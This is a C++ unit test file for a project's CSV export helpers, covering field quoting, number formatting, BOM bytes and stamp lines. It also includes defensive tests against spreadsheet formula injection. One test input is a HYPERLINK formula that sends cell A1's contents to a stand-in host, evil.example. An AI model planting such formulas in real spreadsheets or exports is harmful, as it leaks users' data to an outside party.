// ============================================================================================
// csv_format_test.cpp — E17 1C.2 test 4 and 1C.7 (X1): the CSV field rules of
// cryo/app/csv_format.hpp.
// ============================================================================================
#include <limits>
#include <string>

#include "cryo/app/csv_format.hpp"
#include "golden.hpp"

using namespace cryo::app;
using cryo::testing::check;
using cryo::testing::exitCode;

namespace {
void expectEq(const std::string& actual, const std::string& expected, const std::string& what) {
  check(actual == expected, what, "expected \"" + expected + "\" got \"" + actual + "\"");
}
}  // namespace

int main() {
  // ---- csvField: only comma, quote, CR and LF fields are quoted; quotes are doubled ----
  expectEq(csvField("plain text"), "plain text", "field: plain text is not quoted");
  expectEq(csvField(""), "", "field: empty stays empty");
  expectEq(csvField("a,b"), "\"a,b\"", "field: comma is quoted");
  expectEq(csvField("say \"hi\""), "\"say \"\"hi\"\"\"", "field: quote is quoted and doubled");
  expectEq(csvField("line1\nline2"), "\"line1\nline2\"", "field: LF is quoted");
  expectEq(csvField("a\rb"), "\"a\rb\"", "field: CR is quoted");
  expectEq(csvField("die \"A\", left"), "\"die \"\"A\"\", left\"", "field: comma and quote");
  expectEq(csvField("tab\there;semi"), "tab\there;semi", "field: tab and semicolon are plain");

  // ---- E17 1C.7 (X1): a text cell that starts like a formula is written as text ----
  expectEq(csvField("=1+1"), "'=1+1", "formula: = gets a leading quote");
  expectEq(csvField("+cmd"), "'+cmd", "formula: + gets a leading quote");
  expectEq(csvField("-5"), "'-5", "formula: a TEXT cell with a leading - gets a leading quote");
  expectEq(csvField("@SUM(A1)"), "'@SUM(A1)", "formula: @ gets a leading quote");
  expectEq(csvField("\tx"), "'\tx", "formula: a leading TAB gets a leading quote");
  expectEq(csvField("\rx"), "\"'\rx\"", "formula: a leading CR gets a quote, then CR quotes");
  expectEq(csvField("=HYPERLINK(\"http://evil.example/?\"&A1,\"click\")"),
           "\"'=HYPERLINK(\"\"http://evil.example/?\"\"&A1,\"\"click\"\")\"",
           "formula: the review's label is text, then RFC 4180 quoted");
  expectEq(csvField("@SUM(1+1),\"q\"\nline2"), "\"'@SUM(1+1),\"\"q\"\"\nline2\"",
           "formula: comma, quote and LF after a leading @");
  expectEq(csvField("a=b"), "a=b", "formula: = not at the start is plain");
  expectEq(csvField(" =x"), " =x", "formula: a leading space is not a formula start");
  expectEq(csvField("'quoted"), "'quoted", "formula: a leading quote alone is unchanged");
  expectEq(csvField("T_max_C"), "T_max_C", "formula: an ordinary header is unchanged");
  // Numbers never pass through csvField: csvNumber and csvInt keep a leading minus sign.
  expectEq(csvNumber(-273.15), "-273.14999999999998", "formula: a negative number is unchanged");
  expectEq(csvInt(-7), "-7", "formula: a negative integer is unchanged");
  // Stamp values: a piece after a comma that starts like a formula gets the same quote.
  expectEq(writeStampLines({{"station", "b1/s1"}}, false), "# station: b1/s1\n",
           "stamp: a plain value is unchanged");
  expectEq(writeStampLines({{"station", "b,=X,+Y, -Z"}}, false), "# station: b,'=X,'+Y, -Z\n",
           "stamp: a piece after a comma that starts like a formula is quoted");
  expectEq(writeStampLines({{"station", "b,\"=X\""}}, false), "# station: b,'\"=X\"\n",
           "stamp: a piece after a comma that starts with a double quote is quoted");
  expectEq(writeStampLines({{"mesh", "-1"}}, false), "# mesh: -1\n",
           "stamp: the start of a value follows '# key: ' and is unchanged");

  // ---- csvNumber: %.17g, non-finite is empty ----
  expectEq(csvNumber(0.1), "0.10000000000000001", "number: 0.1 is %.17g");
  expectEq(csvNumber(1.0), "1", "number: 1");
  expectEq(csvNumber(-0.5), "-0.5", "number: -0.5");
  expectEq(csvNumber(std::numeric_limits<double>::quiet_NaN()), "", "number: NaN is empty");
  expectEq(csvNumber(std::numeric_limits<double>::infinity()), "", "number: +inf is empty");
  expectEq(csvNumber(-std::numeric_limits<double>::infinity()), "", "number: -inf is empty");

  // ---- the integer and boolean helpers ----
  expectEq(csvInt(0), "0", "int: 0");
  expectEq(csvInt(-12), "-12", "int: -12");
  expectEq(csvInt(9007199254740993LL), "9007199254740993", "int: beyond 2^53 stays exact");
  expectEq(csvBool(true), "true", "bool: true");
  expectEq(csvBool(false), "false", "bool: false");

  // ---- a two-line table with the BOM on and off ----
  const CsvStampLines stamp = {{"format", "cryostudio-export-1"}, {"table", "demo"}};
  const std::string body = "a,b\n1,2\n";
  const std::string withBom = writeStampLines(stamp, true) + body;
  const std::string noBom = writeStampLines(stamp, false) + body;
  expectEq(withBom, std::string("\xEF\xBB\xBF") + "# format: cryostudio-export-1\n# table: demo\n" + body,
           "table: bom true bytes");
  expectEq(noBom, "# format: cryostudio-export-1\n# table: demo\n" + body, "table: bom false bytes");
  check(withBom.size() > 3 && static_cast<unsigned char>(withBom[0]) == 0xEF &&
            static_cast<unsigned char>(withBom[1]) == 0xBB &&
            static_cast<unsigned char>(withBom[2]) == 0xBF,
        "table: bom true starts with EF BB BF");
  check(!noBom.empty() && noBom[0] == '#', "table: bom false starts with '#'");
  expectEq(writeStampLines(stamp), writeStampLines(stamp, true), "bom defaults to true");

  // ---- writeStampLines: '# key: value', LF endings, no CR ----
  const std::string two = writeStampLines({{"k1", "v1"}, {"k2", "v 2"}}, false);
  expectEq(two, "# k1: v1\n# k2: v 2\n", "stamp: two pairs");
  check(two.find('\r') == std::string::npos, "stamp: LF only");
  expectEq(writeStampLines({{"k", "a\r\nb"}}, false), "# k: a  b\n",
           "stamp: a newline in a value cannot break the line");
  expectEq(writeStampLines({}, false), "", "stamp: no pairs, no bom is empty");

  return exitCode();
}
